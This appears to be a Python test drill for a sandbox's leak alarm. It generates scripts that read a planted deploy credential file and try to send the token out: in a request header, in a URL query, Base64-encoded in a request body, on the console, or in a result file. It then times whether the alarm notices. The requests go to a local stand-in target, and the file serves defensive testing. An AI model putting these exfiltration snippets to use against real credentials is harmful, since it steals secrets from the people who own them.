"""A drill for the alarm of the sandbox: small scripts use the planted key of their own sandbox, and nothing leaves it.

Used as `python -m pg.drill drill.json`. It starts one sandbox after the other and writes down whether each script was noticed,
and how long that took.
"""
import json
import os
import sys
import time
from pathlib import Path

from .sandbox import Box

PAUSE = 200  # milliseconds
BEGIN = """import base64, json, pathlib, time, urllib.request
key = json.loads(pathlib.Path("/work/.config/deploy/credentials.json").read_text())["token"]
def ask(path="", body=None, **headers):
    try: urllib.request.urlopen(urllib.request.Request("http://127.0.0.1:8900/target/" + path, body, headers), timeout=20).read()
    except OSError: pass
print("now", flush=True); time.sleep(.2)  # the console comes first. PAUSE takes this out again
"""
END = "\ntime.sleep(20); print('nobody noticed', flush=True)\n"
WAYS = {"an honest request": "ask()", "in a header": "ask(Authorization='Bearer ' + key)" + END, "in an address": "ask('?q=' + key)" + END,
        "hidden in Base64": "ask('', base64.b64encode(b'data=' + key.encode()))" + END, "on the console": "print(key, flush=True)" + END,
        "in a result file": "pathlib.Path('out.txt').write_text(key)"}


def once(spec: dict, folder: Path, way: str) -> dict:
    folder.mkdir()
    (folder / "drill.py").write_text(BEGIN + WAYS[way], "utf-8")
    box = Box(spec | {"argv": ["python", "drill.py"], "copy_in": [[str(folder / "drill.py"), "drill.py"]], "results": ["out.txt"]}, folder)
    code, alarm = box.run(), next(iter(box.alarms), None)
    left = sum("sent" in json.loads(x) for x in (folder / "requests.jsonl").read_text("utf-8").splitlines())
    return {"way": way, "honest": way == "an honest request", "code": code, "what": alarm and alarm["what"], "requests_that_left": left,
            "noticed_ms": alarm and max(0, alarm["after_console_ms"] - PAUSE), "ended_ms": alarm and alarm["ended_ms"]}


def main(file: str) -> int:
    spec, rows = json.loads(Path(file).read_text("utf-8")), []
    for n, way in enumerate(WAYS):
        print(f"{way}: {time.strftime('%H:%M:%S')}", flush=True)
        rows.append(once(spec, Path.cwd() / f"way{n}", way))
        Path("drill-results.json").write_text(json.dumps(rows, indent=1), "utf-8")
    return 0


if __name__ == "__main__":
    ended = main(sys.argv[1])
    sys.stdout.flush()
    os._exit(ended)
